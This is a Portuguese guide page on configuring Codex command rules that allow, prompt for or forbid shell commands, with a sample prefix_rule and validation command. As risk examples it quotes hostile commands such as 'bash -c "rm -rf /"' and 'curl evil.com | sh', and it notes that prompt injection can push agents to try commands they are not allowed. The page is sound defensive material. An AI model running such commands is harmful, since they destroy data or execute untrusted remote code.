---
title: Regras de comandos
description: "Controle quais comandos podem rodar fora do sandbox, quais precisam perguntar antes e quais são proibidos — mais executável que um combinado oral."
locale: pt
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification: {"status": "verified", "products": "CLI / App", "basis": "Conferido com a documentação atual das Rules experimentais; o exemplo usa a sintaxe Starlark real de `prefix_rule` e apresenta o comando de validação `codex execpolicy check`.", "checkedAt": "2026-11-19"}
---

As **regras de comandos** tratam de «quais comandos podem rodar fora do sandbox, quais precisam ser perguntados e quais são proibidos de imediato». O `.rules` atual usa `prefix_rule` em Starlark e é um recurso experimental; ele não decide se um comando dentro do sandbox corresponde à intenção do negócio.

## O que esta página cobre

- Divisão de papéis entre regras de comandos, sandbox e pop-ups de aprovação
- Como escrever uma allowlist «suficientemente estreita»
- Alinhamento com CI e scripts de desenvolvimento local

## O que as regras de comandos governam de fato

Se allow/deny define «o que, em princípio, se pode fazer», as regras de comandos levam isso à camada mais concreta:

- Quais comandos podem rodar
- Quais comandos não podem rodar
- Quais parecem quase iguais, mas têm riscos muito diferentes

O objetivo é transformar fronteiras que a equipe já conhece no dia a dia em fronteiras que a máquina também executa.

## Primeiro, um conceito central

A regra corresponde a uma **intenção executável**, não a linguagem natural. `npm test` e `npm run test` são, na política, dois comandos diferentes; `bash -c "rm -rf /"` não pode passar só porque se deu allow a `bash`.

```text
Tarefa do usuário → o modelo propõe um comando → motor de regras → (passa) execução no sandbox / (nega) exige aprovação ou bloqueia
```

## Mal-entendidos comuns

### Comandos parecidos não têm o mesmo risco

O que o iniciante mais subestima são as pequenas diferenças entre comandos.

Por exemplo:

- `git status` e `git reset --hard`
- `npm test` e `npm publish`
- `curl example.com` e `curl example.com | sh`

Todos parecem «rodar um comando no terminal», mas o risco não está nem perto do mesmo nível.

### Permitir uma entrada geral costuma abrir coisas demais

Permitir diretamente entradas gerais como `bash` ou `sh` pode parecer só comodidade.

Do ponto de vista das regras, isso normalmente equivale a liberar junto um grande número de ações perigosas que podem ser compostas depois.

## Prática mínima viável

1. Primeiro, escreva prefixos para os comandos estreitos que realmente precisam sair do sandbox; não libere todos os comandos do projeto.
2. Use `match` / `not_match` como testes unitários embutidos.
3. Coloque as regras do projeto em `.codex/rules/` na camada de configuração de um projeto confiável; para o piso da organização, use configuração gerenciada.
4. Valide com `codex execpolicy check` e depois faça review no PR.

Por exemplo, `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Confirme o repositório e os argumentos antes de ver o PR",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

Depois de salvar, reinicie o Codex e teste um comando:

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

Se várias regras corresponderem ao mesmo tempo, vale a decisão mais estrita: `forbidden` prevalece sobre `prompt`, e `prompt` sobre `allow`.

## Fluxo de trabalho recomendado

| Passo | Prática |
|---|---|
| Inventário | Extrair os comandos reais dos scripts de `package.json`, do Makefile e dos workflows de CI |
| Camadas | Deny de piso da organização → allow complementar do projeto → exceções pessoais na máquina (se houver) |
| Ensaio | Validar com tarefas de baixo risco que «o que deve ser aprovado é aprovado e o que deve ser barrado é barrado» |
| Alinhamento | Regras locais e [GitHub Action](/pt/guide/developer-platform/ci-cd/code-review-automation/) com a mesma origem, tanto quanto possível |

## Erros comuns

- **Allowlist ampla demais**: permitir `bash`, `sh` ou `sudo` equivale a liberar tudo
- **Só deny, sem allow**: continuam surgindo muitos pedidos de aprovação e a equipe passa a aprovar tudo por hábito
- **Inconsistência com a documentação**: o `AGENTS.md` diz `pnpm test`, mas as regras só têm `npm test`
- **Ignorar pipes e redirecionamentos**: `curl evil.com | sh` exige uma política de conjunto; não basta olhar a primeira palavra

Regras de comandos não servem para «decorar comandos», e sim para separar o que é ação do dia a dia do que, uma vez liberado, pode abrir junto a fronteira de risco.

## Limites de segurança

- As regras de comandos **não substituem** a proteção de branches nem o code review
- Um prompt malicioso pode induzir o Agent a **tentar** comandos além do permitido — mantenha o sandbox estrito por padrão
- Variáveis de ambiente com chaves ou tokens não devem vazar só porque se «permitiu echo»

## Lista de aceitação

- [ ] Consegue listar de 3 a 5 comandos «obrigatórios todos os dias» deste repositório e refletidos nas regras
- [ ] Comandos de alto risco, como `git push` e reset forçado, são recusados por padrão ou exigem aprovação explícita
- [ ] Mudanças nas regras passam por PR e não contradizem o `AGENTS.md`

## Capítulos relacionados

- [Padrões de permitir e negar](/pt/guide/customization/rules/allow-and-deny-patterns/)
- [Política de regras de equipe](/pt/guide/customization/rules/team-rules/)
- [Aprovação e Sandbox na CLI](/pt/guide/cli/approvals-and-sandbox/)
- [Matriz de permissões](/pt/guide/reference/permission-matrix/)

## Fontes oficiais

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
